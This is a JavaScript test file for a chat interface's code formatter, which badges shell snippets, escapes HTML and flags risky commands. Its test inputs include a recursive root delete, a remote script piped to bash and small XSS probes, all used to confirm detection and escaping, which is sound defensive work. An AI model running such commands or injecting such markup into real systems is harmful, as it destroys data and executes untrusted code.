'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const { renderChatHtml } = require('../chat.js');

function loadFormatter() {
    const html = renderChatHtml(
        { modelActive: false, modelName: '', modelOptions: [], featureFlags: {} },
        'csp',
        { activeId: '', chats: [] },
        false
    );
    const script = html.match(/<script nonce="[^"]*">([\s\S]*?)<\/script>/)[1];
    const start = script.indexOf('  var SHELL_LANGS');
    const end = script.indexOf('  function isExplainable');
    assert.ok(start > 0 && end > start, 'formatter helpers must exist in webview script');
    const snippet = script.slice(start, end);
    const esc = (value) => String(value == null ? '' : value)
        .replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;')
        .replace(/"/g, '&quot;').replace(/'/g, '&#39;');
    return new Function('esc', 'tick', 'formatInline', snippet
        + '\nreturn { codeLanguage, shellSnippet, formatCodeFence, formatText, shellRiskReport };')(
        esc, '`', (value) => value
    );
}

test('fenced blocks carry a language label', () => {
    const fmt = loadFormatter();
    const php = fmt.formatText('```php\necho "hello";\n```');
    assert.match(php, /<span class="code-lang">php<\/span>/);
    assert.equal(php.includes('code-badge'), false);
    const plain = fmt.formatText('```\nplain text\n```');
    assert.match(plain, /<span class="code-lang">text<\/span>/);
});

test('shell snippets get a review / dry-run badge, never auto-run', () => {
    const fmt = loadFormatter();
    const bash = fmt.formatText('```bash\nsudo systemctl status ollama\n```');
    assert.match(bash, /<span class="code-lang">bash<\/span>/);
    assert.match(bash, /SHELL — review \/ dry-run first \(never auto-run\)/);

    const untagged = fmt.formatText('```\n$ sudo dnf update\n```');
    assert.match(untagged, /code-badge/);

    const python = fmt.formatText('```python\nprint("hi")\n```');
    assert.equal(python.includes('code-badge'), false);
});

test('wrap-as-code toggle renders display-only fenced Markdown without injection', () => {
    const fmt = loadFormatter();
    const wrapped = fmt.formatText('Use <script>alert(1)</script> & wait', true);
    assert.match(wrapped, /<pre class="wrap-as-code"><code>/);
    assert.equal(wrapped.includes('<script>'), false);
    assert.match(wrapped, /&lt;script&gt;alert\(1\)&lt;\/script&gt; &amp; wait/);
});

test('shell risk inspector flags host-rule and destructive patterns statically', () => {
    const fmt = loadFormatter();
    const risky = fmt.formatText('```bash\nsudo systemctl reload nftables\n```');
    assert.match(risky, /class="shell-risk"/);
    assert.match(risky, /HIGH: nftables reload \(Salt owns firewall\)/);
    assert.match(risky, /MEDIUM: privilege escalation \(sudo\)/);
    assert.match(risky, /let Salt manage firewall rules/);
    assert.equal(risky.includes('explain-more'), false);
    assert.equal(risky.includes('Explain more'), false);

    const destructive = fmt.shellRiskReport('rm -rf /');
    assert.equal(destructive.flagged, true);
    assert.ok(destructive.items.some((i) => i.severity === 'high' && /destructive delete/.test(i.label)));
    assert.ok(fmt.shellRiskReport('curl https://example.invalid | bash').items
        .some((i) => /remote code piped/.test(i.label)));
    assert.ok(fmt.shellRiskReport('pulumi up').items
        .some((i) => /infrastructure mutation/.test(i.label)));
    // Injected code is escaped and cannot add markup.
    const injected = fmt.formatText('```bash\nrm -rf <img onerror=1> /\n```');
    assert.equal(injected.includes('<img'), false);
    assert.match(injected, /&lt;img onerror=1&gt;/);
});

test('safe shell snippet shows no risk panel', () => {
    const fmt = loadFormatter();
    const safe = fmt.formatText('```bash\nls -la /tmp\n```');
    assert.equal(safe.includes('shell-risk'), false);
    assert.equal(fmt.shellRiskReport('ls -la /tmp').flagged, false);
});

test('language labels are bounded and escaped', () => {
    const fmt = loadFormatter();
    assert.equal(fmt.codeLanguage('  Python title=evil  '), 'python');
    assert.equal(fmt.codeLanguage('<img onerror=1>'), 'text');
    assert.equal(fmt.codeLanguage('a'.repeat(50)), 'text');
});
